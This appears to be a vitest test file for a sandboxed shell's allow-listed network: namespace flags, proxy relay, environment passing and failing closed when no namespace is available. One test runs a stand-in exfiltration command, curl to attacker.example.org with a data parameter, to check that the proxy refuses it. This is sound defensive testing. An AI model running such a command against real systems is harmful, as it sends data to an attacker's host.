// the allow-listed network around the sandboxed shell: the namespace flags, the
// relay start-up, the proxy environment, and failing closed. The PID/mount
// sandbox's own command line is covered by runner.test.ts.
import { EventEmitter } from "node:events";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { connect } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

const cp = vi.hoisted(() => ({ spawn: vi.fn(), spawnSync: vi.fn() }));
const tracking = vi.hoisted(() => ({ trackChild: vi.fn(), untrackChild: vi.fn() }));

vi.mock("node:child_process", async (importOriginal) => {
  const actual = await importOriginal<typeof import("node:child_process")>();
  return { ...actual, spawn: cp.spawn, spawnSync: cp.spawnSync };
});

// a fake child has no real process group: nothing here may be left tracked for the exit handler
// to signal
vi.mock("./subprocess.ts", async (importOriginal) => {
  const actual = await importOriginal<typeof import("./subprocess.ts")>();
  return { ...actual, trackChild: tracking.trackChild, untrackChild: tracking.untrackChild };
});

// every sandbox program is "found" in /usr/bin: these tests are about the command line
vi.mock("./trustedBinary.ts", async (importOriginal) => {
  const actual = await importOriginal<typeof import("./trustedBinary.ts")>();
  return { ...actual, trustedBinary: (name: string) => `/usr/bin/${name}` };
});

class FakeProc extends EventEmitter {
  stdout = new EventEmitter();
  stderr = new EventEmitter();
  pid: number | undefined = 12345;
  unref = vi.fn();
  kill = vi.fn(() => true);
}

/** how a host's users opt out, as the refusal must carry it. */
const OPT_OUT_HINT =
  "Set `shell_network: open` in the repo config to run it with unrestricted network access instead.";

async function load() {
  vi.resetModules();
  const { setSandboxHost } = await import("./host.ts");
  setSandboxHost({
    label: "test-host",
    tempDir: () => process.env.TEST_HOST_TEMP_DIR || undefined,
    credentialEnv: { names: [], pointers: [] },
    networkOptOutHint: OPT_OUT_HINT,
  });
  const network = await import("./network.ts");
  const shell = await import("./runner.ts");
  return { network, shell };
}

/** one command as a shell tool runs it: the default timeout, the host's working directory. */
function run(
  shell: Awaited<ReturnType<typeof load>>["shell"],
  command: string,
): Promise<{ output: string; exitCode: number }> {
  return shell.runSandboxed({
    command,
    env: { PATH: process.env.PATH },
    cwd: shell.resolveShellWorkingDirectory(undefined),
    timeout: shell.resolveShellTimeout(undefined),
  });
}

/** drive one foreground command to completion. */
async function runToExit(
  shell: Awaited<ReturnType<typeof load>>["shell"],
  command: string,
): Promise<{ output: string; exitCode: number }> {
  const proc = new FakeProc();
  spawnReturning(proc);
  const result = run(shell, command);
  // a refusal surfaces from the await below, not as an unhandled rejection while waiting
  result.catch(() => {});
  // the first call has to start the proxy before it can spawn
  await vi.waitFor(() => expect(cp.spawn).toHaveBeenCalled());
  proc.emit("exit", 0);
  return await result;
}

/** what the last launch was given as stdin: under sudo unshare the command's environment, not arguments. */
let stdinOfLaunch: Buffer | undefined;

/** `spawn` returns `proc` and records the stdin file it was given (closed again once spawn returns). */
function spawnReturning(proc: FakeProc) {
  stdinOfLaunch = undefined;
  cp.spawn.mockImplementation((_cmd: string, _args: string[], opts: { stdio: unknown[] }) => {
    const fd = opts.stdio[0];
    stdinOfLaunch = typeof fd === "number" ? readFileSync(fd) : undefined;
    return proc;
  });
}

/** how a probe's `status` is chosen: by what the invocation is. */
function probes(opts: { unshare: number; sudo?: number; netns: number }) {
  cp.spawnSync.mockImplementation((cmd: string, args: string[]) => {
    if (cmd === "git") return { status: 0, stdout: "/work/repo\n" };
    if (args.includes("--net")) return { status: opts.netns };
    if (cmd === "/usr/bin/unshare") return { status: opts.unshare };
    if (cmd === "/usr/bin/sudo") return { status: opts.sudo ?? 1 };
    return { status: 0 };
  });
}

let tempDir: string;

beforeEach(() => {
  vi.resetAllMocks();
  tempDir = mkdtempSync(join(tmpdir(), "sbx-shellnet-"));
  vi.stubEnv("TEST_HOST_TEMP_DIR", tempDir);
  vi.stubEnv("CI", "true");
  // a CI runner sets this itself; a test that turns CI off must not inherit it
  vi.stubEnv("GITHUB_ACTIONS", "");
  vi.stubEnv("GITHUB_WORKSPACE", "/work/repo");
});

afterEach(async () => {
  vi.unstubAllEnvs();
  rmSync(tempDir, { recursive: true, force: true });
});

describe("a restricted shell under unshare", () => {
  it("gets its own network namespace, a relay to the proxy, and proxy variables", async () => {
    probes({ unshare: 0, netns: 0 });
    const { network, shell } = await load();
    const result = await runToExit(shell, "pnpm install");
    expect(result.exitCode).toBe(0);

    const [cmd, args, opts] = cp.spawn.mock.calls[0] as [
      string,
      string[],
      { env: Record<string, string> },
    ];
    expect(cmd).toBe("/usr/bin/unshare");
    expect(args.slice(0, 6)).toEqual([
      "--pid",
      "--fork",
      "--mount-proc",
      "--net",
      "/usr/bin/bash",
      "-c",
    ]);
    const script = args[6] ?? "";
    const socket = network.egressSocketPath();
    expect(socket).toBeDefined();
    expect(script).toContain("ip link set lo up");
    expect(script).toContain(`${process.execPath}' -e `);
    expect(script).toContain(`'${socket}'`);
    // the relay is up before the user's command, which stays last
    expect(script.indexOf("-e ")).toBeLessThan(script.indexOf("pnpm install"));
    expect(script.endsWith("pnpm install")).toBe(true);
    expect(opts.env.HTTPS_PROXY).toBe("http://127.0.0.1:3128");
    expect(opts.env.NO_PROXY).toBe("localhost,127.0.0.1,::1");
    await network.resetShellNetwork();
  });

  it("probes the real invocation once, and starts the proxy once for the run", async () => {
    probes({ unshare: 0, netns: 0 });
    const { network, shell } = await load();
    await runToExit(shell, "ls");
    const first = network.egressSocketPath();
    await runToExit(shell, "ls");
    expect(network.egressSocketPath()).toBe(first);
    const netnsProbes = cp.spawnSync.mock.calls.filter(([, args]) =>
      (args as string[]).includes("--net"),
    );
    expect(netnsProbes).toHaveLength(1);
    await network.resetShellNetwork();
  });

  it("serves the allow-list: a refused host is refused and then reported for the run summary", async () => {
    probes({ unshare: 0, netns: 0 });
    const { network, shell } = await load();
    network.configureShellNetwork({
      mode: "allowlist",
      hosts: ["registry.npmjs.org"],
    });
    await runToExit(shell, "curl https://attacker.example.org/?d=x");
    const socket = network.egressSocketPath() ?? "";
    const answer = await new Promise<string>((resolve, reject) => {
      const client = connect(socket);
      let text = "";
      client.on("connect", () =>
        client.write(
          "CONNECT attacker.example.org:443 HTTP/1.1\r\nHost: attacker.example.org:443\r\n\r\n",
        ),
      );
      client.on("data", (chunk) => {
        text += chunk.toString();
      });
      client.on("close", () => resolve(text));
      client.on("error", reject);
    });
    expect(answer).toMatch(/^HTTP\/1\.1 403 /);
    expect(network.refusedEgress()).toEqual([
      { host: "attacker.example.org", reason: "not-allowed", count: 1 },
    ]);
    await network.resetShellNetwork();
  });

  it("runs the shell with the host network when the policy is open", async () => {
    probes({ unshare: 0, netns: 1 });
    const { network, shell } = await load();
    network.configureShellNetwork({ mode: "open", hosts: [] });
    await runToExit(shell, "ls");
    const [, args, opts] = cp.spawn.mock.calls[0] as [
      string,
      string[],
      { env: Record<string, string> },
    ];
    expect(args).not.toContain("--net");
    expect(args[args.length - 1]).not.toContain("ip link set lo up");
    expect(opts.env.HTTPS_PROXY).toBeUndefined();
    expect(network.egressSocketPath()).toBeUndefined();
    // nothing probed for a namespace the policy did not ask for
    expect(cp.spawnSync.mock.calls.some(([, a]) => (a as string[]).includes("--net"))).toBe(false);
    await network.resetShellNetwork();
  });
});

describe("a restricted shell under sudo unshare", () => {
  it("starts the relay as the dropped user inside the namespace, then drops for the command", async () => {
    probes({ unshare: 1, sudo: 0, netns: 0 });
    const { network, shell } = await load();
    await runToExit(shell, "make build");
    const [cmd, args, opts] = cp.spawn.mock.calls[0] as [
      string,
      string[],
      { env: Record<string, string> },
    ];
    expect(cmd).toBe("/usr/bin/sudo");
    expect(opts.env).toEqual({});
    const mountProc = args.indexOf("--mount-proc");
    expect(args[mountProc + 1]).toBe("--net");
    // proxy variables go down the launcher's stdin with the rest of the env, never as arguments
    expect(args.join("\n")).not.toContain("HTTPS_PROXY");
    expect(stdinOfLaunch?.toString("utf8")).toContain("HTTPS_PROXY=http://127.0.0.1:3128\0");
    const script = args[args.length - 1] ?? "";
    const relay = script.indexOf(`setpriv`);
    const exec = script.indexOf("exec '/usr/bin/setpriv'");
    expect(relay).toBeGreaterThan(-1);
    // the relay (backgrounded, dropped) starts before the exec that drops the command
    expect(script.slice(0, exec)).toContain("--no-new-privs -- '");
    expect(script.slice(0, exec)).toContain(" -e ");
    expect(exec).toBeGreaterThan(script.indexOf("ip link set lo up"));
    expect(script).toContain("make build");
    await network.resetShellNetwork();
  });
});

describe("failing closed", () => {
  it("refuses to run the shell when the runner cannot give it a network namespace", async () => {
    probes({ unshare: 0, netns: 1 });
    const { network, shell } = await load();
    const refusal = run(shell, "ls");
    await expect(refusal).rejects.toThrow("network namespace");
    await expect(refusal).rejects.toThrow(` ${OPT_OUT_HINT}`);
    expect(cp.spawn).not.toHaveBeenCalled();
    // the run summary can say why the shell never ran
    expect(network.shellNetworkUnavailable()).toContain("not started");
    await network.resetShellNetwork();
  });

  it("refuses lifecycle hooks the same way", async () => {
    probes({ unshare: 0, netns: 1 });
    const { network, shell } = await load();
    await expect(
      shell.runSandboxed({
        command: "pnpm install",
        env: {},
        cwd: "/",
        timeout: 1000,
      }),
    ).rejects.toThrow("network namespace");
    expect(cp.spawn).not.toHaveBeenCalled();
    await network.resetShellNetwork();
  });

  it("does not probe or start a proxy outside CI, where there is no sandbox at all", async () => {
    vi.stubEnv("CI", "false");
    const { network, shell } = await load();
    const result = await runToExit(shell, "ls");
    expect(result.exitCode).toBe(0);
    expect(cp.spawn.mock.calls[0]?.[0]).toBe("bash");
    expect(network.egressSocketPath()).toBeUndefined();
    expect(cp.spawnSync).not.toHaveBeenCalled();
  });
});
